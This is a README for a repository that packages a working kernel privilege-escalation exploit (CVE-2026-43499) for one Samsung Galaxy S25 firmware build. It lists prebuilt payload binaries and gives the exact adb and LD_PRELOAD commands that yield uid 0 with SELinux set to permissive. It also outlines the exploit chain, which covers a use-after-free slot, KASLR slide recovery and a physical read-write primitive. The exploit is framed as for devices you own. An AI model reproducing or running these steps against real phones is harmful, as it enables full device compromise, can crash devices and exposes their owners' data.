# s25-ayb4-temproot

TEMPRoot for the Samsung Galaxy S25 **SM-S931B** (codename `pa1q`) on firmware
**`S931BXXU1AYB4`** (Android 15, One UI 7, SPL 2025-02-01, kernel
`6.6.30-android15-8-30455426-abogkiS931BXXU1AYB4-4k`) with a locked bootloader.

Port of the [Root My Galaxy Payloads](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads)
CVE-2026-43499 payload to this exact build.

Memory-only: nothing is flashed, dm-verity and verified boot stay intact, the bootloader
stays locked, the Knox warranty bit is untouched. Root is gone after a reboot.

## Status

| Item | Value |
| --- | --- |
| Device | SM-S931B (pa1q), Snapdragon 8 Elite |
| Firmware | `S931BXXU1AYB4` (AP3A.240905.015.A2), SPL 2025-02-01 |
| Kernel | `6.6.30-android15-8-30455426-abogkiS931BXXU1AYB4-4k` |
| Result | `uid=0(root)`, context `u:r:kernel:s0`, SELinux `Permissive` |
| Device test (2026-12-31) | 1st launch failed (`window=0` x3 at fops stage); 2nd launch succeeded, attempt 1/24 |
| KASLR (that boot) | base `0xffffffd58b600000`, slide `0x150b600000` |
| Persistence | none (RAM only, reboot clears it) |

## Prebuilt payload

| File | Size | SHA-256 |
| --- | --- | --- |
| `prebuilt/pa1q-S931BXXU1AYB4/cve-2026-43499-app.release.so` | 95400 | `18e00c98c0469dd3d6460893667d4a2ff215f4143c5fc7af73dff7f123fff35b` |
| `prebuilt/pa1q-S931BXXU1AYB4/cve-2026-43499-root` | 27056 | `01998cde5f5fa77f58506aa8b51b1c7fbeffe8c26d2021741087f6c86103ca25` |
| `prebuilt/pa1q-S931BXXU1AYB4/cve-2026-43499` (LD_PRELOAD variant) | 106448 | `303475dc5f3bbc0aa0b17b7d31f1138af562ac041faac29cf3e158e63787e52f` |

## Run

From `adb shell` (or through the script):

```sh
adb push prebuilt/pa1q-S931BXXU1AYB4/cve-2026-43499-app.release.so /data/local/tmp/cve-2026-43499-app.so
adb push prebuilt/pa1q-S931BXXU1AYB4/cve-2026-43499-root /data/local/tmp/cve-2026-43499-root
adb shell chmod 755 /data/local/tmp/cve-2026-43499-root
adb shell 'CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root LD_PRELOAD=/data/local/tmp/cve-2026-43499-app.so /system/bin/id'
# supervisor tries up to 24 attempts
adb shell "/data/local/tmp/cve-2026-43499-root -c 'id; getenforce'"
# -> uid=0(root) ... context=u:r:kernel:s0 ; Permissive
```

`scripts/run-ayb4.sh` does the push and the run for you.

If a launch ends with `exploit failed after 24 independent attempts`, run the LD_PRELOAD
command again (fresh process). A failed launch leaves the p0 slot state dirty; a fresh run
re-scans the p0 candidates. On the test device the second launch succeeded at attempt 1/24.

A failed attempt can panic and reboot the phone (kernel exploit); rerun after boot.

## What this port adds

Compared to the upstream [Root My Galaxy Payloads](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads)
source snapshot (main `6e3223e`):

- `src/targets/pa1q-S931BXXU1AYB4/target.h` and `p0_fingerprint.h`: new exact-build target
  (variant label `pa1q-S931BXXU1AYB4-app-physical-p0-oracle`):
  - offsets from this build's kernel kallsyms and BTF layouts;
  - p0 fingerprint rows generated from the raw `Image` (`Image[0x1f0000 - slide]`);
  - `BUILD_FINGERPRINT` = `samsung/pa1qxeea/pa1q:15/AP3A.240905.015.A2/S931BXXU1AYB4_OXM1AYB4:user/release-keys`.
- `src/main.c`: `APP_FOPS_STAGE_ATTEMPTS` retry loop (3 attempts, fresh fops page per attempt)
  instead of a single fops-stage try.
- `src/slide_app.c`, `src/preload.c`, `src/common.h`: a `window=0` miss at the fops stage no
  longer marks the state as writer-started; after a verified p0 oracle restore the state is
  published clean (`app_publish_p0_clean()`), so the supervisor can retry.
- `Makefile`: MINGW (Windows) toolchain path support.

Full diff: `docs/ayb4-changes.patch`.

## How it works (notes for this build)

1. CVE-2026-43499 futex PI use-after-free: the app-domain payload (LD_PRELOAD supervisor)
   drives the stale `rt_mutex_waiter` stack slot with `pselect` fd_set words.
2. Physical p0 oracle: candidates `0x0 .. 0x1f0000` step `0x10000`; the fingerprint matches
   kernel `Image[0x1f0000 - slide]`. Gate/probe pages are restored after the check.
3. KASLR slide comes from the physical data (`slide-kaslr-ok`), base for the test run:
   `0xffffffd58b600000` (slide `0x150b600000`).
4. Pipe physrw primitive: `rw64=1/1`, `uid=2000->0`.
5. Result: root context `u:r:kernel:s0`, SELinux `Permissive`.
6. `cve-2026-43499-root -c '<cmd>'` runs commands as root (su daemon helper).

## Provenance

- Base source: [BuSung-dev/Root-My-Galaxy-Payloads](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads)
  (Apache-2.0), main `6e3223e`, plus the modifications listed above.
- Target data derived from the device itself: this build's kernel kallsyms, BTF and raw
  kernel image (the device was on the original One UI 7 firmware, S931BXXU1AYB4).
- Device-tested 2026-12-31 on SM-S931B (serial not included), bootloader locked, verified
  boot green. Success log: `docs/2026-12-31-success.log`; first failed launch:
  `docs/2026-12-31-attempt1-fail.log`.

## Limitations

- Exact build only: offsets are build-specific; another firmware or kernel will not work.
- Temporary root: lost on reboot. No persistence, no module loading.
- A failed attempt can panic and reboot the device.
- Do not update the phone (OTA) before trying: newer firmwares need a new target.

## Credits

- Root My Galaxy / Root My Galaxy Payloads (BuSung-dev): the CVE-2026-43499 exploit source
  and the payload framework (Apache-2.0).
- GhostLock (CVE-2026-43499) analyses and ports (JoinChang/ghostlock-oneplus,
  woshimaniubi8/CVE-2026-43499-root-KernelSU and others).

## License

Apache-2.0, see [LICENSE](LICENSE) and [NOTICE](NOTICE).

For research and for devices you own. Use only where you are authorised.